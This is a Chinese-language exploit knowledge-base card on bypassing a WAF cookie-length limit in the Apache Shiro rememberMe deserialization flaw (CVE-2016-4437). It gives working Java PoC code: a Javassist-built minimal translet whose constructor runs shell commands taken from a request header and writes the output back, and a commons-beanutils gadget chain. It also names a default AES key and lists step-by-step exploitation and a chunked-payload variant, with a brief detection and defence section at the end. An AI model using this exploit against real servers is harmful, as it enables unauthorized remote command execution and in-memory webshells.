---
id: web-java-framework-shiro-rememberme-javassist-minimal-translet-cookie-limit
title: Shiro rememberMe 被 WAF 限制在约 3500 字符无法塞入内存马时：生成端用 Javassist 动态构造仅带构造函数的极小 AbstractTranslet 类压缩字节码，再走 Shiro 自带 CB 链打入
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-rememberme-javassist-minimal-translet
tags:
- java
- shiro
- rememberme
- deserialization
- javassist
- templatesimpl
- memshell
- waf-bypass
- commons-beanutils
cve:
- CVE-2016-4437
severity: critical
confidence: high
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1073
  verified_at: '2026-12-11T19:52:09+08:00'
  notes: 已对照原文与6张截图核对：3500字符长度约束、Javassist极小Translet（仅构造器、setMajorVersion50、不实现transform）原理、CB链PoC与端到端回显截图一致；dedup为related非重复，属生成端压缩载荷单请求链，与两段式、抬头上限、classData加载等存量卡机制不同；未本机复现PoC
url: /docs/web/java/framework/shiro/web-java-framework-shiro-rememberme-javassist-minimal-translet-cookie-limit/
draft: false
kb_aliases:
- Shiro Cookie 长度限制绕过
- Javassist 动态构造 Translet
- 最小字节码内存马
- 构造函数内存马
- Shiro-550 短载荷
---

# 一句话结论

Shiro-550 的 rememberMe 反序列化入口存在，但 WAF/网关把 Cookie 长度限制在约 3500 字符、常规内存马载荷（手写 `AbstractTranslet` 子类 + 完整 gadget 链）超长打不进去时，可以在**生成端**用 Javassist 动态生成一个只含构造函数的极小 `AbstractTranslet` 子类：构造函数里从当前请求取命令并回显，类体不实现 `transform` 等方法、不引入多余类型，字节码显著变小，再装入 `TemplatesImpl._bytecodes` 经 Shiro 1.2.4 自带的 commons-beanutils 链（CB 链）投递，即可在长度限制内完成命令执行/内存马效果。

# 原理

- **入口是 Shiro-550 rememberMe 反序列化**：Cookie 值为 `Base64(IV + AES-CBC(Java 序列化数据))`，密钥泄露或为默认值（如 `kPH+bIxk5D2deZiIxcaaaA==`）时，服务端会解密并 `readObject`，链尾落到 `TemplatesImpl`，其 `newTransformer()→getTransletInstance()→defineTransletClasses()` 会 `defineClass` `_bytecodes` 中的类并 `newInstance()`。
- **长度瓶颈在两层**：一是 Cookie 本身有实测约 3500 字符的上限（网关/WAF 对 rememberMe 的长度校验），二是若还叠加 Tomcat 8KB 请求头上限，整条序列化数据都必须很小。常规做法是把恶意类手写成 `extends AbstractTranslet` 的完整 Java 类：必须实现两个 `transform` 方法、`import` 一批 xalan/XML 类型，还常带静态块；类文件与常量池偏大，序列化后轻易越过限制，工具遍历所有现成链都打不通。
- **Javassist 动态构造为什么能变小**：用 `ClassPool.makeClass` 生成类并 `setSuperclass(com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet)` 只满足 `TemplatesImpl` 对"translet 必须可强转 `AbstractTranslet`"的类型要求；类中**只添加一个构造函数**，把执行逻辑全部写在构造函数体内，并用全限定名直接引用类，不生成多余方法、字段和导入。字节码层面一个非抽象类可以不实现继承来的抽象方法（只有真正调用到未实现方法时才抛 `AbstractMethodError`），而本利用路径只走到 `newInstance()` 触发构造函数，不会调用 `transform`，因此类能正常加载、实例化并执行载荷。
- **为什么在构造函数里执行**：`TemplatesImpl.getTransletInstance()` 对 `_bytecodes` 定义的类调用无参构造器，构造函数必然执行；把"取 request/response → 读命令 → 执行 → 回显"写进构造器，等于一个无文件落地的内存马效果，且不依赖 `transform` 的调用时机。
- **为什么用 Shiro 自带 CB 链**：Shiro 1.2.4 会间接引入 commons-beanutils 1.8.3（目标只引 shiro 也可能有 CB），因此可用 `BeanComparator + PriorityQueue + TemplatesImpl` 的无 CC 依赖链；但生成端 pom 必须把 commons-beanutils 固定在 1.8.3、commons-collections 固定在 3.1 等与目标一致/兼容的版本，否则 `serialVersionUID` 对不上反序列化直接失败。Shiro 内置的 CB 只带部分 commons-collections 类，生成端仍需完整 CC 依赖才方便构造。
- **低版本 JDK 兼容**：`clazz.getClassFile().setMajorVersion(50)` 把 class 版本压到 JDK 6 级别，避免高版本 javac/Javassist 默认版本在低 JDK 目标上 `UnsupportedClassVersionError`。

# 触发条件

- 目标为 Shiro，rememberMe 反序列化可用：使用默认或已爆破/泄露的 AES 密钥（CVE-2016-4437 场景），classpath 有可用 gadget（本文用 Shiro 自带 commons-beanutils 1.8.3 的 CB 链）。
- 存在对 rememberMe 长度的限制（WAF/网关约 3500 字符，或 Tomcat 8KB 请求头上限），常规长载荷被拒；响应中没有可利用回显/出网，需要内存马式命令执行。
- 回显依赖 Spring：构造器内通过 `RequestContextHolder` 取当前 `HttpServletRequest/Response`，要求当前线程已绑定请求上下文（如 Spring 的 `RequestContextFilter` 先于 Shiro 过滤器执行）；否则需换用从 Tomcat `RequestInfo.req` 反射取 request 的回显链（见关联卡）。
- 目标 JDK 与生成类版本兼容（`setMajorVersion(50)` 后可在 JDK 6+ 运行）；未被 RASP/`ObjectInputFilter` 拦截 `TemplatesImpl`/`defineClass`。

# 利用步骤

1. 指纹：登录/任意页面抓包见 `rememberMe=` 字段，判定 Shiro；用默认 key 或字典爆破 AES 密钥（如命中 `kPH+bIxk5D2deZiIxcaaaA==`）。
2. 先用常规链探测：若工具遍历现成 gadget 全部无回显且响应异常/被截断，结合网关说明判断为 rememberMe 长度限制（实测约 3500 字符）。
3. 生成端写 `DynamicClassGenerator`：Javassist 创建类，删除默认构造器，添加执行型构造函数（从请求头读命令、`ProcessBuilder` 执行、写回响应），`setMajorVersion(50)`，`setSuperclass(AbstractTranslet)`，`toBytecode()` 取字节码。
4. 构造 CB 链：`TemplatesImpl` 的 `_bytecodes` 填入上一步字节码，`_name` 任意、`_tfactory` 为新 `TransformerFactoryImpl`；`BeanComparator(null, String.CASE_INSENSITIVE_ORDER)` 先以占位元素建 `PriorityQueue`，反射把 `property` 改为 `outputProperties`、把 `queue` 数组替换为 `{templates, templates}`。
5. 序列化后用 Shiro 同款 `AesCipherService` 以命中密钥 AES 加密再 Base64，作为 `Cookie: rememberMe=<base64>` 发送；同时带上命令头（如 `C: id`），响应体中读取命令输出。
6. 若需更复杂载荷且长度仍不够，可改用分块方式：多个短 payload 各以追加方式向目标可写路径写一段 Base64，最后一个包解码还原为大 class 再加载（见变体与关联的边界说明）。

# PoC

最小化生成器（核心逻辑，省略 import/异常处理）：

```java
CtClass clazz = ClassPool.getDefault().makeClass("A");
clazz.removeConstructor(clazz.getDeclaredConstructors()[0]);
clazz.addConstructor(CtNewConstructor.make(
  "public A() throws Exception {"
+ "  org.springframework.web.context.request.RequestAttributes ra ="
+ "    org.springframework.web.context.request.RequestContextHolder.getRequestAttributes();"
+ "  javax.servlet.http.HttpServletRequest req ="
+ "    ((org.springframework.web.context.request.ServletRequestAttributes) ra).getRequest();"
+ "  javax.servlet.http.HttpServletResponse resp ="
+ "    ((org.springframework.web.context.request.ServletRequestAttributes) ra).getResponse();"
+ "  String[] cmd = new String[]{\"sh\", \"-c\", req.getHeader(\"C\")};"
+ "  byte[] r = new java.util.Scanner(new ProcessBuilder(cmd).start().getInputStream())"
+ "    .useDelimiter(\"\\\\A\").next().getBytes();"
+ "  resp.getWriter().write(new String(r));"
+ "  resp.getWriter().flush();"
+ "}", clazz));
clazz.getClassFile().setMajorVersion(50); // 兼容低版本 JDK
clazz.setSuperclass(ClassPool.getDefault().get(
  "com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet"));
byte[] bytecode = clazz.toBytecode();
```

打包 CB 链（`setField` 为反射赋值辅助函数）：

```java
TemplatesImpl t = new TemplatesImpl();
setField(t, "_bytecodes", new byte[][]{bytecode});
setField(t, "_name", "x");
setField(t, "_tfactory", new TransformerFactoryImpl());

BeanComparator cmp = new BeanComparator(null, String.CASE_INSENSITIVE_ORDER);
PriorityQueue<Object> q = new PriorityQueue<>(2, cmp);
q.add("1"); q.add("1");
setField(cmp, "property", "outputProperties");
setField(q, "queue", new Object[]{t, t});

// serialize(q) -> AesCipherService.encrypt(bytes, key) -> Base64 -> Cookie: rememberMe=...
```

# 变体与关联

- 变体（分块传输）：若真正要执行的字节码仍偏大，可让每个短 payload 的静态块/构造器以追加方式把一段 Base64 写到目标固定文件，最后一个包读取并 `Base64.decode` 写成 `Evil.class`。该思路只是"把大字节码拆小搬运"的原语，文章未演示后续如何加载 `Evil.class` 完成闭环，单独使用不构成完整链，实战需自行补加载步骤。
- 关联：[[web-java-framework-shiro-rememberme-two-stage-memshell-loader]]（短 ShellLoader + POST body 传大类的两段式，同为长度限制绕过但机制不同）；[[web-java-framework-shiro-rememberme-header-size-reflect-raise-limit-memshell]]（反射抬高 Tomcat 8KB 请求头上限，而非压缩载荷）；[[web-java-framework-shiro-550-hardcoded-key-deserialization]]（Shiro-550 入口与默认密钥）；[[web-java-framework-shiro-rememberme-filter-memshell-static-block]]（静态块注册 Filter 内存马，可作为本文构造器载荷的替代执行点）。
- 边界：`RequestContextHolder` 回显依赖 Spring 请求上下文已绑定；不满足时构造器内 NPE，载荷不执行。`setMajorVersion(50)` 过低也可能在目标 JDK 上缺少部分常量池校验优化，需按目标 JDK 调整。

# 检测与防御

- 检测：rememberMe Cookie 长度贴近限制值（或明显大于正常用户会话值）；解密后序列化流中出现 `TemplatesImpl`、`BeanComparator`、`PriorityQueue`；应用日志出现 `AbstractMethodError`、`TemplatesImpl` 相关的 `InstantiationException` 或构造器异常；短时间内同一来源多次携带不同短 rememberMe 请求（分块变体特征）。
- 防御：升级 Shiro 并替换默认/弱 AES 密钥（长度限制不是安全边界，只是抬高门槛）；部署 `ObjectInputFilter`/反序列化白名单，拦截 `TemplatesImpl` 与危险 gadget；RASP 拦截 `defineClass`/`newInstance` 链；WAF 同时校验 Cookie 长度与解密后结构（若持密钥）；禁用不必要的 rememberMe。
- 说明：本文是"载荷压缩"环节，完整利用仍以 Shiro-550 入口与可用密钥/gadget 为前提；severity 记 critical（构造器命令执行+回显），confidence high（文章给出端到端命令回显截图；未在本机复现）。
